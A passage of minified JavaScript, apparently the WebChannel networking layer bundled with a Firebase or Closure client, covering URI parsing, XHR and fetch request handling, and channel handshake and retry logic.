  if (this.g) {
    var e = wt(this.g),
      t = this.g.ja();
    this.C < t.length &&
      (po(this), Ol(this, e, t), this.i && e != 4 && ln(this));
  }
};
function uu(e, t) {
  var r = e.C,
    n = t.indexOf(
      `
`,
      r,
    );
  return n == -1
    ? Bn
    : ((r = Number(t.substring(r, n))),
      isNaN(r)
        ? wi
        : ((n += 1),
          n + r > t.length ? Bn : ((t = t.substr(n, r)), (e.C = n + r), t)));
}
I.cancel = function () {
  (this.J = !0), Vt(this);
};
function ln(e) {
  (e.Y = Date.now() + e.P), Dl(e, e.P);
}
function Dl(e, t) {
  if (e.B != null) throw Error("WatchDog timer not null");
  e.B = sn(Me(e.lb, e), t);
}
function po(e) {
  e.B && (B.clearTimeout(e.B), (e.B = null));
}
I.lb = function () {
  this.B = null;
  const e = Date.now();
  0 <= e - this.Y
    ? (lu(this.j, this.A),
      this.L != 2 && (Jr(), Oe(17)),
      Vt(this),
      (this.o = 2),
      Br(this))
    : Dl(this, this.Y - e);
};
function Br(e) {
  e.l.H == 0 || e.J || ic(e.l, e);
}
function Vt(e) {
  po(e);
  var t = e.M;
  t && typeof t.ra == "function" && t.ra(),
    (e.M = null),
    os(e.V),
    Sl(e.U),
    e.g && ((t = e.g), (e.g = null), t.abort(), t.ra());
}
function vi(e, t) {
  try {
    var r = e.l;
    if (r.H != 0 && (r.g == e || xi(r.h, e))) {
      if (!e.K && xi(r.h, e) && r.H == 3) {
        try {
          var n = r.Ja.g.parse(t);
        } catch {
          n = null;
        }
        if (Array.isArray(n) && n.length == 3) {
          var o = n;
          if (o[0] == 0) {
            e: if (!r.u) {
              if (r.g)
                if (r.g.G + 3e3 < e.G) $n(r), yo(r);
                else break e;
              ms(r), Oe(18);
            }
          } else
            (r.Fa = o[1]),
              0 < r.Fa - r.V &&
                37500 > o[2] &&
                r.M &&
                r.A == 0 &&
                !r.v &&
                (r.v = sn(Me(r.ib, r), 6e3));
          if (1 >= Wl(r.h) && r.na) {
            try {
              r.na();
            } catch {}
            r.na = void 0;
          }
        } else Wt(r, 11);
      } else if (((e.K || r.g == e) && $n(r), !Dn(t)))
        for (o = r.Ja.g.parse(t), t = 0; t < o.length; t++) {
          let f = o[t];
          if (((r.V = f[0]), (f = f[1]), r.H == 2))
            if (f[0] == "c") {
              (r.J = f[1]), (r.oa = f[2]);
              const u = f[3];
              u != null && ((r.qa = u), r.j.info("VER=" + r.qa));
              const g = f[4];
              g != null && ((r.Ga = g), r.j.info("SVER=" + r.Ga));
              const m = f[5];
              m != null &&
                typeof m == "number" &&
                0 < m &&
                ((n = 1.5 * m),
                (r.K = n),
                r.j.info("backChannelRequestTimeoutMs_=" + n)),
                (n = r);
              const x = e.g;
              if (x) {
                const A = x.g
                  ? x.g.getResponseHeader("X-Client-Wire-Protocol")
                  : null;
                if (A) {
                  var i = n.h;
                  i.g ||
                    (A.indexOf("spdy") == -1 &&
                      A.indexOf("quic") == -1 &&
                      A.indexOf("h2") == -1) ||
                    ((i.j = i.l),
                    (i.g = new Set()),
                    i.h && (hs(i, i.h), (i.h = null)));
                }
                if (n.F) {
                  const j = x.g
                    ? x.g.getResponseHeader("X-HTTP-Session-Id")
                    : null;
                  j && ((n.Da = j), de(n.G, n.F, j));
                }
              }
              (r.H = 3),
                r.l && r.l.Ba(),
                r.ca &&
                  ((r.S = Date.now() - e.G),
                  r.j.info("Handshake RTT: " + r.S + "ms")),
                (n = r);
              var a = e;
              if (((n.wa = lc(n, n.I ? n.oa : null, n.Y)), a.K)) {
                Kl(n.h, a);
                var l = a,
                  c = n.K;
                c && l.setTimeout(c), l.B && (po(l), ln(l)), (n.g = a);
              } else nc(n);
              0 < r.i.length && vo(r);
            } else (f[0] != "stop" && f[0] != "close") || Wt(r, 7);
          else
            r.H == 3 &&
              (f[0] == "stop" || f[0] == "close"
                ? f[0] == "stop"
                  ? Wt(r, 7)
                  : gs(r)
                : f[0] != "noop" && r.l && r.l.Aa(f),
              (r.A = 0));
        }
    }
    Jr(4);
  } catch {}
}
function du(e) {
  if (e.Z && typeof e.Z == "function") return e.Z();
  if (
    (typeof Map != "undefined" && e instanceof Map) ||
    (typeof Set != "undefined" && e instanceof Set)
  )
    return Array.from(e.values());
  if (typeof e == "string") return e.split("");
  if (io(e)) {
    for (var t = [], r = e.length, n = 0; n < r; n++) t.push(e[n]);
    return t;
  }
  (t = []), (r = 0);
  for (n in e) t[r++] = e[n];
  return t;
}
function pu(e) {
  if (e.sa && typeof e.sa == "function") return e.sa();
  if (!e.Z || typeof e.Z != "function") {
    if (typeof Map != "undefined" && e instanceof Map)
      return Array.from(e.keys());
    if (!(typeof Set != "undefined" && e instanceof Set)) {
      if (io(e) || typeof e == "string") {
        var t = [];
        e = e.length;
        for (var r = 0; r < e; r++) t.push(r);
        return t;
      }
      (t = []), (r = 0);
      for (const n in e) t[r++] = n;
      return t;
    }
  }
}
function Bl(e, t) {
  if (e.forEach && typeof e.forEach == "function") e.forEach(t, void 0);
  else if (io(e) || typeof e == "string")
    Array.prototype.forEach.call(e, t, void 0);
  else
    for (var r = pu(e), n = du(e), o = n.length, i = 0; i < o; i++)
      t.call(void 0, n[i], r && r[i], e);
}
var Fl = RegExp(
  "^(?:([^:/?#.]+):)?(?://(?:([^\\\\/?#]*)@)?([^\\\\/?#]*?)(?::([0-9]+))?(?=[\\\\/?#]|$))?([^?#]+)?(?:\\?([^#]*))?(?:#([\\s\\S]*))?$",
);
function gu(e, t) {
  if (e) {
    e = e.split("&");
    for (var r = 0; r < e.length; r++) {
      var n = e[r].indexOf("="),
        o = null;
      if (0 <= n) {
        var i = e[r].substring(0, n);
        o = e[r].substring(n + 1);
      } else i = e[r];
      t(i, o ? decodeURIComponent(o.replace(/\+/g, " ")) : "");
    }
  }
}
function qt(e, t) {
  if (
    ((this.g = this.s = this.j = ""),
    (this.m = null),
    (this.o = this.l = ""),
    (this.h = !1),
    e instanceof qt)
  ) {
    (this.h = t !== void 0 ? t : e.h),
      Fn(this, e.j),
      (this.s = e.s),
      (this.g = e.g),
      Hn(this, e.m),
      (this.l = e.l),
      (t = e.i);
    var r = new Qr();
    (r.i = t.i),
      t.g && ((r.g = new Map(t.g)), (r.h = t.h)),
      x1(this, r),
      (this.o = e.o);
  } else
    e && (r = String(e).match(Fl))
      ? ((this.h = !!t),
        Fn(this, r[1] || "", !0),
        (this.s = Mr(r[2] || "")),
        (this.g = Mr(r[3] || "", !0)),
        Hn(this, r[4]),
        (this.l = Mr(r[5] || "", !0)),
        x1(this, r[6] || "", !0),
        (this.o = Mr(r[7] || "")))
      : ((this.h = !!t), (this.i = new Qr(null, this.h)));
}
qt.prototype.toString = function () {
  var e = [],
    t = this.j;
  t && e.push(Nr(t, C1, !0), ":");
  var r = this.g;
  return (
    (r || t == "file") &&
      (e.push("//"),
      (t = this.s) && e.push(Nr(t, C1, !0), "@"),
      e.push(
        encodeURIComponent(String(r)).replace(/%25([0-9a-fA-F]{2})/g, "%$1"),
      ),
      (r = this.m),
      r != null && e.push(":", String(r))),
    (r = this.l) &&
      (this.g && r.charAt(0) != "/" && e.push("/"),
      e.push(Nr(r, r.charAt(0) == "/" ? wu : bu, !0))),
    (r = this.i.toString()) && e.push("?", r),
    (r = this.o) && e.push("#", Nr(r, vu)),
    e.join("")
  );
};
function xt(e) {
  return new qt(e);
}
function Fn(e, t, r) {
  (e.j = r ? Mr(t, !0) : t), e.j && (e.j = e.j.replace(/:$/, ""));
}
function Hn(e, t) {
  if (t) {
    if (((t = Number(t)), isNaN(t) || 0 > t))
      throw Error("Bad port number " + t);
    e.m = t;
  } else e.m = null;
}
function x1(e, t, r) {
  t instanceof Qr
    ? ((e.i = t), xu(e.i, e.h))
    : (r || (t = Nr(t, yu)), (e.i = new Qr(t, e.h)));
}
function de(e, t, r) {
  e.i.set(t, r);
}
function go(e) {
  return (
    de(
      e,
      "zx",
      Math.floor(2147483648 * Math.random()).toString(36) +
        Math.abs(Math.floor(2147483648 * Math.random()) ^ Date.now()).toString(
          36,
        ),
    ),
    e
  );
}
function Mr(e, t) {
  return e
    ? t
      ? decodeURI(e.replace(/%25/g, "%2525"))
      : decodeURIComponent(e)
    : "";
}
function Nr(e, t, r) {
  return typeof e == "string"
    ? ((e = encodeURI(e).replace(t, mu)),
      r && (e = e.replace(/%25([0-9a-fA-F]{2})/g, "%$1")),
      e)
    : null;
}
function mu(e) {
  return (
    (e = e.charCodeAt(0)),
    "%" + ((e >> 4) & 15).toString(16) + (e & 15).toString(16)
  );
}
var C1 = /[#\/\?@]/g,
  bu = /[#\?:]/g,
  wu = /[#\?]/g,
  yu = /[#\?@]/g,
  vu = /#/g;
function Qr(e, t) {
  (this.h = this.g = null), (this.i = e || null), (this.j = !!t);
}
function Dt(e) {
  e.g ||
    ((e.g = new Map()),
    (e.h = 0),
    e.i &&
      gu(e.i, function (t, r) {
        e.add(decodeURIComponent(t.replace(/\+/g, " ")), r);
      }));
}
I = Qr.prototype;
I.add = function (e, t) {
  Dt(this), (this.i = null), (e = xr(this, e));
  var r = this.g.get(e);
  return r || this.g.set(e, (r = [])), r.push(t), (this.h += 1), this;
};
function Hl(e, t) {
  Dt(e),
    (t = xr(e, t)),
    e.g.has(t) && ((e.i = null), (e.h -= e.g.get(t).length), e.g.delete(t));
}
function $l(e, t) {
  return Dt(e), (t = xr(e, t)), e.g.has(t);
}
I.forEach = function (e, t) {
  Dt(this),
    this.g.forEach(function (r, n) {
      r.forEach(function (o) {
        e.call(t, o, n, this);
      }, this);
    }, this);
};
I.sa = function () {
  Dt(this);
  const e = Array.from(this.g.values()),
    t = Array.from(this.g.keys()),
    r = [];
  for (let n = 0; n < t.length; n++) {
    const o = e[n];
    for (let i = 0; i < o.length; i++) r.push(t[n]);
  }
  return r;
};
I.Z = function (e) {
  Dt(this);
  let t = [];
  if (typeof e == "string")
    $l(this, e) && (t = t.concat(this.g.get(xr(this, e))));
  else {
    e = Array.from(this.g.values());
    for (let r = 0; r < e.length; r++) t = t.concat(e[r]);
  }
  return t;
};
I.set = function (e, t) {
  return (
    Dt(this),
    (this.i = null),
    (e = xr(this, e)),
    $l(this, e) && (this.h -= this.g.get(e).length),
    this.g.set(e, [t]),
    (this.h += 1),
    this
  );
};
I.get = function (e, t) {
  return e ? ((e = this.Z(e)), 0 < e.length ? String(e[0]) : t) : t;
};
function zl(e, t, r) {
  Hl(e, t),
    0 < r.length && ((e.i = null), e.g.set(xr(e, t), Xi(r)), (e.h += r.length));
}
I.toString = function () {
  if (this.i) return this.i;
  if (!this.g) return "";
  const e = [],
    t = Array.from(this.g.keys());
  for (var r = 0; r < t.length; r++) {
    var n = t[r];
    const i = encodeURIComponent(String(n)),
      a = this.Z(n);
    for (n = 0; n < a.length; n++) {
      var o = i;
      a[n] !== "" && (o += "=" + encodeURIComponent(String(a[n]))), e.push(o);
    }
  }
  return (this.i = e.join("&"));
};
function xr(e, t) {
  return (t = String(t)), e.j && (t = t.toLowerCase()), t;
}
function xu(e, t) {
  t &&
    !e.j &&
    (Dt(e),
    (e.i = null),
    e.g.forEach(function (r, n) {
      var o = n.toLowerCase();
      n != o && (Hl(this, n), zl(this, o, r));
    }, e)),
    (e.j = t);
}
var Cu = class {
  constructor(e, t) {
    (this.h = e), (this.g = t);
  }
};
function Ul(e) {
  (this.l = e || _u),
    B.PerformanceNavigationTiming
      ? ((e = B.performance.getEntriesByType("navigation")),
        (e =
          0 < e.length &&
          (e[0].nextHopProtocol == "hq" || e[0].nextHopProtocol == "h2")))
      : (e = !!(B.g && B.g.Ka && B.g.Ka() && B.g.Ka().ec)),
    (this.j = e ? this.l : 1),
    (this.g = null),
    1 < this.j && (this.g = new Set()),
    (this.h = null),
    (this.i = []);
}
var _u = 10;
function Vl(e) {
  return e.h ? !0 : e.g ? e.g.size >= e.j : !1;
}
function Wl(e) {
  return e.h ? 1 : e.g ? e.g.size : 0;
}
function xi(e, t) {
  return e.h ? e.h == t : e.g ? e.g.has(t) : !1;
}
function hs(e, t) {
  e.g ? e.g.add(t) : (e.h = t);
}
function Kl(e, t) {
  e.h && e.h == t ? (e.h = null) : e.g && e.g.has(t) && e.g.delete(t);
}
Ul.prototype.cancel = function () {
  if (((this.i = Zl(this)), this.h)) this.h.cancel(), (this.h = null);
  else if (this.g && this.g.size !== 0) {
    for (const e of this.g.values()) e.cancel();
    this.g.clear();
  }
};
function Zl(e) {
  if (e.h != null) return e.i.concat(e.h.F);
  if (e.g != null && e.g.size !== 0) {
    let t = e.i;
    for (const r of e.g.values()) t = t.concat(r.F);
    return t;
  }
  return Xi(e.i);
}
function us() {}
us.prototype.stringify = function (e) {
  return B.JSON.stringify(e, void 0);
};
us.prototype.parse = function (e) {
  return B.JSON.parse(e, void 0);
};
function Lu() {
  this.g = new us();
}
function ku(e, t, r) {
  const n = r || "";
  try {
    Bl(e, function (o, i) {
      let a = o;
      nn(o) && (a = ns(o)), t.push(n + i + "=" + encodeURIComponent(a));
    });
  } catch (o) {
    throw (t.push(n + "type=" + encodeURIComponent("_badmap")), o);
  }
}
function Eu(e, t) {
  const r = new fo();
  if (B.Image) {
    const n = new Image();
    (n.onload = wn(vn, r, n, "TestLoadImage: loaded", !0, t)),
      (n.onerror = wn(vn, r, n, "TestLoadImage: error", !1, t)),
      (n.onabort = wn(vn, r, n, "TestLoadImage: abort", !1, t)),
      (n.ontimeout = wn(vn, r, n, "TestLoadImage: timeout", !1, t)),
      B.setTimeout(function () {
        n.ontimeout && n.ontimeout();
      }, 1e4),
      (n.src = e);
  } else t(!1);
}
function vn(e, t, r, n, o) {
  try {
    (t.onload = null),
      (t.onerror = null),
      (t.onabort = null),
      (t.ontimeout = null),
      o(n);
  } catch {}
}
function mo(e) {
  (this.l = e.fc || null), (this.j = e.ob || !1);
}
_e(mo, ls);
mo.prototype.g = function () {
  return new bo(this.l, this.j);
};
mo.prototype.i = (function (e) {
  return function () {
    return e;
  };
})({});
function bo(e, t) {
  Ce.call(this),
    (this.F = e),
    (this.u = t),
    (this.m = void 0),
    (this.readyState = ds),
    (this.status = 0),
    (this.responseType =
      this.responseText =
      this.response =
      this.statusText =
        ""),
    (this.onreadystatechange = null),
    (this.v = new Headers()),
    (this.h = null),
    (this.C = "GET"),
    (this.B = ""),
    (this.g = !1),
    (this.A = this.j = this.l = null);
}
_e(bo, Ce);
var ds = 0;
I = bo.prototype;
I.open = function (e, t) {
  if (this.readyState != ds)
    throw (this.abort(), Error("Error reopening a connection"));
  (this.C = e), (this.B = t), (this.readyState = 1), en(this);
};
I.send = function (e) {
  if (this.readyState != 1)
    throw (this.abort(), Error("need to call open() first. "));
  this.g = !0;
  const t = {
    headers: this.v,
    method: this.C,
    credentials: this.m,
    cache: void 0,
  };
  e && (t.body = e),
    (this.F || B)
      .fetch(new Request(this.B, t))
      .then(this.$a.bind(this), this.ka.bind(this));
};
I.abort = function () {
  (this.response = this.responseText = ""),
    (this.v = new Headers()),
    (this.status = 0),
    this.j && this.j.cancel("Request was aborted.").catch(() => {}),
    1 <= this.readyState &&
      this.g &&
      this.readyState != 4 &&
      ((this.g = !1), cn(this)),
    (this.readyState = ds);
};
I.$a = function (e) {
  if (
    this.g &&
    ((this.l = e),
    this.h ||
      ((this.status = this.l.status),
      (this.statusText = this.l.statusText),
      (this.h = e.headers),
      (this.readyState = 2),
      en(this)),
    this.g && ((this.readyState = 3), en(this), this.g))
  )
    if (this.responseType === "arraybuffer")
      e.arrayBuffer().then(this.Ya.bind(this), this.ka.bind(this));
    else if (typeof B.ReadableStream != "undefined" && "body" in e) {
      if (((this.j = e.body.getReader()), this.u)) {
        if (this.responseType)
          throw Error(
            'responseType must be empty for "streamBinaryChunks" mode responses.',
          );
        this.response = [];
      } else
        (this.response = this.responseText = ""), (this.A = new TextDecoder());
      ql(this);
    } else e.text().then(this.Za.bind(this), this.ka.bind(this));
};
function ql(e) {
  e.j.read().then(e.Xa.bind(e)).catch(e.ka.bind(e));
}
I.Xa = function (e) {
  if (this.g) {
    if (this.u && e.value) this.response.push(e.value);
    else if (!this.u) {
      var t = e.value ? e.value : new Uint8Array(0);
      (t = this.A.decode(t, { stream: !e.done })) &&
        (this.response = this.responseText += t);
    }
    e.done ? cn(this) : en(this), this.readyState == 3 && ql(this);
  }
};
I.Za = function (e) {
  this.g && ((this.response = this.responseText = e), cn(this));
};
I.Ya = function (e) {
  this.g && ((this.response = e), cn(this));
};
I.ka = function () {
  this.g && cn(this);
};
function cn(e) {
  (e.readyState = 4), (e.l = null), (e.j = null), (e.A = null), en(e);
}
I.setRequestHeader = function (e, t) {
  this.v.append(e, t);
};
I.getResponseHeader = function (e) {
  return (this.h && this.h.get(e.toLowerCase())) || "";
};
I.getAllResponseHeaders = function () {
  if (!this.h) return "";
  const e = [],
    t = this.h.entries();
  for (var r = t.next(); !r.done; )
    (r = r.value), e.push(r[0] + ": " + r[1]), (r = t.next());
  return e.join(`\r
`);
};
function en(e) {
  e.onreadystatechange && e.onreadystatechange.call(e);
}
Object.defineProperty(bo.prototype, "withCredentials", {
  get: function () {
    return this.m === "include";
  },
  set: function (e) {
    this.m = e ? "include" : "same-origin";
  },
});
var Au = B.JSON.parse;
function me(e) {
  Ce.call(this),
    (this.headers = new Map()),
    (this.u = e || null),
    (this.h = !1),
    (this.C = this.g = null),
    (this.I = ""),
    (this.m = 0),
    (this.j = ""),
    (this.l = this.G = this.v = this.F = !1),
    (this.B = 0),
    (this.A = null),
    (this.K = Gl),
    (this.L = this.M = !1);
}
_e(me, Ce);
var Gl = "",
  Iu = /^https?$/i,
  Su = ["POST", "PUT"];
I = me.prototype;
I.Oa = function (e) {
  this.M = e;
};
I.ha = function (e, t, r, n) {
  if (this.g)
    throw Error(
      "[goog.net.XhrIo] Object is active with another request=" +
        this.I +
        "; newUri=" +
        e,
    );
  (t = t ? t.toUpperCase() : "GET"),
    (this.I = e),
    (this.j = ""),
    (this.m = 0),
    (this.F = !1),
    (this.h = !0),
    (this.g = this.u ? this.u.g() : bi.g()),
    (this.C = this.u ? v1(this.u) : v1(bi)),
    (this.g.onreadystatechange = Me(this.La, this));
  try {
    (this.G = !0), this.g.open(t, String(e), !0), (this.G = !1);
  } catch (i) {
    _1(this, i);
    return;
  }
  if (((e = r || ""), (r = new Map(this.headers)), n))
    if (Object.getPrototypeOf(n) === Object.prototype)
      for (var o in n) r.set(o, n[o]);
    else if (typeof n.keys == "function" && typeof n.get == "function")
      for (const i of n.keys()) r.set(i, n.get(i));
    else throw Error("Unknown input type for opt_headers: " + String(n));
  (n = Array.from(r.keys()).find((i) => i.toLowerCase() == "content-type")),
    (o = B.FormData && e instanceof B.FormData),
    !(0 <= ul(Su, t)) ||
      n ||
      o ||
      r.set("Content-Type", "application/x-www-form-urlencoded;charset=utf-8");
  for (const [i, a] of r) this.g.setRequestHeader(i, a);
  this.K && (this.g.responseType = this.K),
    "withCredentials" in this.g &&
      this.g.withCredentials !== this.M &&
      (this.g.withCredentials = this.M);
  try {
    Jl(this),
      0 < this.B &&
        ((this.L = Tu(this.g))
          ? ((this.g.timeout = this.B), (this.g.ontimeout = Me(this.ua, this)))
          : (this.A = is(this.ua, this.B, this))),
      (this.v = !0),
      this.g.send(e),
      (this.v = !1);
  } catch (i) {
    _1(this, i);
  }
};
function Tu(e) {
  return Gr && Z5() && typeof e.timeout == "number" && e.ontimeout !== void 0;
}
I.ua = function () {
  typeof Gi != "undefined" &&
    this.g &&
    ((this.j = "Timed out after " + this.B + "ms, aborting"),
    (this.m = 8),
    Ae(this, "timeout"),
    this.abort(8));
};
function _1(e, t) {
  (e.h = !1),
    e.g && ((e.l = !0), e.g.abort(), (e.l = !1)),
    (e.j = t),
    (e.m = 5),
    Xl(e),
    wo(e);
}
function Xl(e) {
  e.F || ((e.F = !0), Ae(e, "complete"), Ae(e, "error"));
}
I.abort = function (e) {
  this.g &&
    this.h &&
    ((this.h = !1),
    (this.l = !0),
    this.g.abort(),
    (this.l = !1),
    (this.m = e || 7),
    Ae(this, "complete"),
    Ae(this, "abort"),
    wo(this));
};
I.N = function () {
  this.g &&
    (this.h && ((this.h = !1), (this.l = !0), this.g.abort(), (this.l = !1)),
    wo(this, !0)),
    me.$.N.call(this);
};
I.La = function () {
  this.s || (this.G || this.v || this.l ? Yl(this) : this.kb());
};
I.kb = function () {
  Yl(this);
};
function Yl(e) {
  if (
    e.h &&
    typeof Gi != "undefined" &&
    (!e.C[1] || wt(e) != 4 || e.da() != 2)
  ) {
    if (e.v && wt(e) == 4) is(e.La, 0, e);
    else if ((Ae(e, "readystatechange"), wt(e) == 4)) {
      e.h = !1;
      try {
        const l = e.da();
        e: switch (l) {
          case 200:
          case 201:
          case 202:
          case 204:
          case 206:
          case 304:
          case 1223:
            var t = !0;
            break e;
          default:
            t = !1;
        }
        var r;
        if (!(r = t)) {
          var n;
          if ((n = l === 0)) {
            var o = String(e.I).match(Fl)[1] || null;
            if (!o && B.self && B.self.location) {
              var i = B.self.location.protocol;
              o = i.substr(0, i.length - 1);
            }
            n = !Iu.test(o ? o.toLowerCase() : "");
          }
          r = n;
        }
        if (r) Ae(e, "complete"), Ae(e, "success");
        else {
          e.m = 6;
          try {
            var a = 2 < wt(e) ? e.g.statusText : "";
          } catch {
            a = "";
          }
          (e.j = a + " [" + e.da() + "]"), Xl(e);
        }
      } finally {
        wo(e);
      }
    }
  }
}
function wo(e, t) {
  if (e.g) {
    Jl(e);
    const r = e.g,
      n = e.C[0] ? On : null;
    (e.g = null), (e.C = null), t || Ae(e, "ready");
    try {
      r.onreadystatechange = n;
    } catch {}
  }
}
function Jl(e) {
  e.g && e.L && (e.g.ontimeout = null),
    e.A && (B.clearTimeout(e.A), (e.A = null));
}
function wt(e) {
  return e.g ? e.g.readyState : 0;
}
I.da = function () {
  try {
    return 2 < wt(this) ? this.g.status : -1;
  } catch {
    return -1;
  }
};
I.ja = function () {
  try {
    return this.g ? this.g.responseText : "";
  } catch {
    return "";
  }
};
I.Wa = function (e) {
  if (this.g) {
    var t = this.g.responseText;
    return e && t.indexOf(e) == 0 && (t = t.substring(e.length)), Au(t);
  }
};
function L1(e) {
  try {
    if (!e.g) return null;
    if ("response" in e.g) return e.g.response;
    switch (e.K) {
      case Gl:
      case "text":
        return e.g.responseText;
      case "arraybuffer":
        if ("mozResponseArrayBuffer" in e.g) return e.g.mozResponseArrayBuffer;
    }
    return null;
  } catch {
    return null;
  }
}
I.Ia = function () {
  return this.m;
};
I.Sa = function () {
  return typeof this.j == "string" ? this.j : String(this.j);
};
function Ql(e) {
  let t = "";
  return (
    Ji(e, function (r, n) {
      (t += n),
        (t += ":"),
        (t += r),
        (t += `\r
`);
    }),
    t
  );
}
function ps(e, t, r) {
  e: {
    for (n in r) {
      var n = !1;
      break e;
    }
    n = !0;
  }
  n ||
    ((r = Ql(r)),
    typeof e == "string"
      ? r != null && encodeURIComponent(String(r))
      : de(e, t, r));
}
function Er(e, t, r) {
  return (r && r.internalChannelParams && r.internalChannelParams[e]) || t;
}
function ec(e) {
  (this.Ga = 0),
    (this.i = []),
    (this.j = new fo()),
    (this.oa =
      this.wa =
      this.G =
      this.Y =
      this.g =
      this.Da =
      this.F =
      this.ma =
      this.o =
      this.U =
      this.s =
        null),
    (this.fb = this.W = 0),
    (this.cb = Er("failFast", !1, e)),
    (this.M = this.v = this.u = this.m = this.l = null),
    (this.aa = !0),
    (this.ta = this.Fa = this.V = -1),
    (this.ba = this.A = this.C = 0),
    (this.ab = Er("baseRetryDelayMs", 5e3, e)),
    (this.hb = Er("retryDelaySeedMs", 1e4, e)),
    (this.eb = Er("forwardChannelMaxRetries", 2, e)),
    (this.xa = Er("forwardChannelRequestTimeoutMs", 2e4, e)),
    (this.va = (e && e.xmlHttpFactory) || void 0),
    (this.Ha = (e && e.dc) || !1),
    (this.K = void 0),
    (this.I = (e && e.supportsCrossDomainXhr) || !1),
    (this.J = ""),
    (this.h = new Ul(e && e.concurrentRequestLimit)),
    (this.Ja = new Lu()),
    (this.P = (e && e.fastHandshake) || !1),
    (this.O = (e && e.encodeInitMessageHeaders) || !1),
    this.P && this.O && (this.O = !1),
    (this.bb = (e && e.bc) || !1),
    e && e.Ea && this.j.Ea(),
    e && e.forceLongPolling && (this.aa = !1),
    (this.ca = (!this.P && this.aa && e && e.detectBufferingProxy) || !1),
    (this.na = void 0),
    (this.S = 0),
    (this.L = !1),
    (this.pa = this.B = null);
}
I = ec.prototype;
I.qa = 8;
I.H = 1;
function gs(e) {
  if ((tc(e), e.H == 3)) {
    var t = e.W++,
      r = xt(e.G);
    de(r, "SID", e.J),
      de(r, "RID", t),
      de(r, "TYPE", "terminate"),
      fn(e, r),
      (t = new an(e, e.j, t, void 0)),
      (t.L = 2),
      (t.v = go(xt(r))),
      (r = !1),
      B.navigator &&
        B.navigator.sendBeacon &&
        (r = B.navigator.sendBeacon(t.v.toString(), "")),
      !r && B.Image && ((new Image().src = t.v), (r = !0)),
      r || ((t.g = cc(t.l, null)), t.g.ha(t.v)),
      (t.G = Date.now()),
      ln(t);
  }
  ac(e);
}
function yo(e) {
  e.g && (bs(e), e.g.cancel(), (e.g = null));
}
function tc(e) {
  yo(e),
    e.u && (B.clearTimeout(e.u), (e.u = null)),
    $n(e),
    e.h.cancel(),
    e.m && (typeof e.m == "number" && B.clearTimeout(e.m), (e.m = null));
}
function vo(e) {
  Vl(e.h) || e.m || ((e.m = !0), kl(e.Na, e), (e.C = 0));
}
function Mu(e, t) {
  return Wl(e.h) >= e.h.j - (e.m ? 1 : 0)
    ? !1
    : e.m
      ? ((e.i = t.F.concat(e.i)), !0)
      : e.H == 1 || e.H == 2 || e.C >= (e.cb ? 0 : e.eb)
        ? !1
        : ((e.m = sn(Me(e.Na, e, t), sc(e, e.C))), e.C++, !0);
}
I.Na = function (e) {
  if (this.m)
    if (((this.m = null), this.H == 1)) {
      if (!e) {
        (this.W = Math.floor(1e5 * Math.random())), (e = this.W++);
        const o = new an(this, this.j, e, void 0);
        let i = this.s;
        if (
          (this.U && (i ? ((i = bl(i)), wl(i, this.U)) : (i = this.U)),
          this.o !== null || this.O || ((o.I = i), (i = null)),
          this.P)
        )
          e: {
            for (var t = 0, r = 0; r < this.i.length; r++) {
              t: {
                var n = this.i[r];
                if (
                  "__data__" in n.g &&
                  ((n = n.g.__data__), typeof n == "string")
                ) {
                  n = n.length;
                  break t;
                }
                n = void 0;
              }
              if (n === void 0) break;
              if (((t += n), 4096 < t)) {
                t = r;
                break e;
              }
              if (t === 4096 || r === this.i.length - 1) {
                t = r + 1;
                break e;
              }
            }
            t = 1e3;
          }
        else t = 1e3;
        (t = rc(this, o, t)),
          (r = xt(this.G)),
          de(r, "RID", e),
          de(r, "CVER", 22),
          this.F && de(r, "X-HTTP-Session-Id", this.F),
          fn(this, r),
          i &&
            (this.O
              ? (t = "headers=" + encodeURIComponent(String(Ql(i))) + "&" + t)
              : this.o && ps(r, this.o, i)),
          hs(this.h, o),
          this.bb && de(r, "TYPE", "init"),
          this.P
            ? (de(r, "$req", t),
              de(r, "SID", "null"),
              (o.ba = !0),
              yi(o, r, null))
            : yi(o, r, t),
          (this.H = 2);
      }
    } else
      this.H == 3 &&
        (e ? k1(this, e) : this.i.length == 0 || Vl(this.h) || k1(this));
};
function k1(e, t) {
  var r;
  t ? (r = t.m) : (r = e.W++);
  const n = xt(e.G);
  de(n, "SID", e.J),
    de(n, "RID", r),
    de(n, "AID", e.V),
    fn(e, n),
    e.o && e.s && ps(n, e.o, e.s),
    (r = new an(e, e.j, r, e.C + 1)),
    e.o === null && (r.I = e.s),
    t && (e.i = t.F.concat(e.i)),
    (t = rc(e, r, 1e3)),
    r.setTimeout(
      Math.round(0.5 * e.xa) + Math.round(0.5 * e.xa * Math.random()),
    ),
    hs(e.h, r),
    yi(r, n, t);
}
function fn(e, t) {
  e.ma &&
    Ji(e.ma, function (r, n) {
      de(t, n, r);
    }),
    e.l &&
      Bl({}, function (r, n) {
        de(t, n, r);
      });
}
function rc(e, t, r) {
  r = Math.min(e.i.length, r);
  var n = e.l ? Me(e.l.Va, e.l, e) : null;
  e: {
    var o = e.i;
    let i = -1;
    for (;;) {
      const a = ["count=" + r];
      i == -1
        ? 0 < r
          ? ((i = o[0].h), a.push("ofs=" + i))
          : (i = 0)
        : a.push("ofs=" + i);
      let l = !0;
      for (let c = 0; c < r; c++) {
        let f = o[c].h;
        const u = o[c].g;
        if (((f -= i), 0 > f)) (i = Math.max(0, o[c].h - 100)), (l = !1);
        else
          try {
            ku(u, a, "req" + f + "_");
          } catch {
            n && n(u);
          }
      }
      if (l) {
        n = a.join("&");
        break e;
      }
    }
  }
  return (e = e.i.splice(0, r)), (t.F = e), n;
}
function nc(e) {
  e.g || e.u || ((e.ba = 1), kl(e.Ma, e), (e.A = 0));
}
function ms(e) {
  return e.g || e.u || 3 <= e.A
    ? !1
    : (e.ba++, (e.u = sn(Me(e.Ma, e), sc(e, e.A))), e.A++, !0);
}
I.Ma = function () {
  if (
    ((this.u = null),
    oc(this),
    this.ca && !(this.L || this.g == null || 0 >= this.S))
  ) {
    var e = 2 * this.S;
    this.j.info("BP detection timer enabled: " + e),
      (this.B = sn(Me(this.jb, this), e));
  }
};
I.jb = function () {
  this.B &&
    ((this.B = null),
    this.j.info("BP detection timeout reached."),
    this.j.info("Buffering proxy detected and switch to long-polling!"),
    (this.M = !1),
    (this.L = !0),
    Oe(10),
    yo(this),
    oc(this));
};
function bs(e) {
  e.B != null && (B.clearTimeout(e.B), (e.B = null));
}
function oc(e) {
  (e.g = new an(e, e.j, "rpc", e.ba)),
    e.o === null && (e.g.I = e.s),
    (e.g.O = 0);
  var t = xt(e.wa);
  de(t, "RID", "rpc"),
    de(t, "SID", e.J),
